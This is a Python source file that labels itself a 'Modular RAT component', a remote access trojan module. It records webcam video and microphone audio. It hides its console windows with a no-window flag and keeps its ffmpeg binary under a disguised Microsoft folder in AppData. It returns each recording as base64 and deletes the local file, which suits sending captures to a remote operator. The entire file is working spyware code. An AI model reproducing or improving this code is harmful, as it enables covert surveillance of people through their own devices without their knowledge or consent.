# Camera Module - Webcam and Audio Recording
# Modular RAT component

import subprocess
import sys
import os
import base64
import tempfile
import uuid
import re
from datetime import datetime

APPDATA = os.environ.get('APPDATA', '')
FFMPEG_PATH = os.path.join(APPDATA, "Microsoft", "Windows", "FFmpeg", "ffmpeg.exe")

RECORD_PRESETS = {
    "high": {"resolution": "1920x1080", "fps": 30, "crf": 20},
    "medium": {"resolution": "1280x720", "fps": 20, "crf": 25},
    "low": {"resolution": "854x480", "fps": 15, "crf": 30}
}

def is_ffmpeg_installed():
    return os.path.exists(FFMPEG_PATH) or any(
        os.path.exists(os.path.join(p, 'ffmpeg.exe')) 
        for p in os.environ.get('PATH', '').split(';')
    )

def get_ffmpeg():
    return FFMPEG_PATH if os.path.exists(FFMPEG_PATH) else 'ffmpeg'

def list_devices():
    """List video and audio devices"""
    try:
        result = subprocess.run(
            [get_ffmpeg(), '-list_devices', 'true', '-f', 'dshow', '-i', 'dummy'],
            capture_output=True, text=True, creationflags=0x08000000, timeout=10
        )
        video, audio = [], []
        current = None
        for line in result.stderr.split('\n'):
            if 'DirectShow video' in line: current = 'video'
            elif 'DirectShow audio' in line: current = 'audio'
            elif '"' in line and 'Alternative' not in line:
                m = re.search(r'"([^"]+)"', line)
                if m:
                    if current == 'video': video.append(m.group(1))
                    elif current == 'audio': audio.append(m.group(1))
        return {"video": video, "audio": audio}
    except:
        return {"video": [], "audio": []}

def record_webcam(duration=10, quality="medium"):
    """Record from webcam"""
    if not is_ffmpeg_installed():
        return {"error": "FFmpeg not installed"}
    
    devices = list_devices()
    camera = devices["video"][0] if devices["video"] else None
    if not camera:
        return {"error": "No camera found"}
    
    q = RECORD_PRESETS.get(quality, RECORD_PRESETS["medium"])
    duration = min(max(duration, 1), 120)
    output = os.path.join(tempfile.gettempdir(), f"cam_{uuid.uuid4().hex[:6]}.mp4")
    
    cmd = [
        get_ffmpeg(), '-y',
        '-f', 'dshow', '-i', f'video={camera}',
        '-t', str(duration),
        '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', str(q['crf']),
        '-pix_fmt', 'yuv420p', output
    ]
    
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        proc.communicate(timeout=duration + 30)
        
        if os.path.exists(output) and os.path.getsize(output) > 1000:
            with open(output, 'rb') as f:
                data = base64.b64encode(f.read()).decode()
            size = os.path.getsize(output)
            os.remove(output)
            return {"data": data, "filename": "webcam.mp4", "size": size}
        return {"error": "Recording failed"}
    except Exception as e:
        return {"error": str(e)}
    finally:
        try: os.remove(output)
        except: pass

def record_audio(duration=10):
    """Record from microphone"""
    if not is_ffmpeg_installed():
        return {"error": "FFmpeg not installed"}
    
    devices = list_devices()
    mic = devices["audio"][0] if devices["audio"] else None
    if not mic:
        return {"error": "No microphone found"}
    
    duration = min(max(duration, 1), 120)
    output = os.path.join(tempfile.gettempdir(), f"audio_{uuid.uuid4().hex[:6]}.wav")
    
    cmd = [
        get_ffmpeg(), '-y',
        '-f', 'dshow', '-i', f'audio={mic}',
        '-t', str(duration),
        '-acodec', 'pcm_s16le', '-ar', '44100', '-ac', '2', output
    ]
    
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        proc.communicate(timeout=duration + 10)
        
        if os.path.exists(output) and os.path.getsize(output) > 1000:
            with open(output, 'rb') as f:
                data = base64.b64encode(f.read()).decode()
            size = os.path.getsize(output)
            os.remove(output)
            return {"data": data, "filename": "audio.wav", "size": size}
        return {"error": "Audio recording failed"}
    except Exception as e:
        return {"error": str(e)}
    finally:
        try: os.remove(output)
        except: pass

# CLI entry point
if __name__ == "__main__":
    import json
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--devices":
            print(json.dumps(list_devices()))
        elif action == "--webcam":
            dur = int(sys.argv[2]) if len(sys.argv) > 2 else 10
            print(json.dumps(record_webcam(dur)))
        elif action == "--audio":
            dur = int(sys.argv[2]) if len(sys.argv) > 2 else 10
            print(json.dumps(record_audio(dur)))
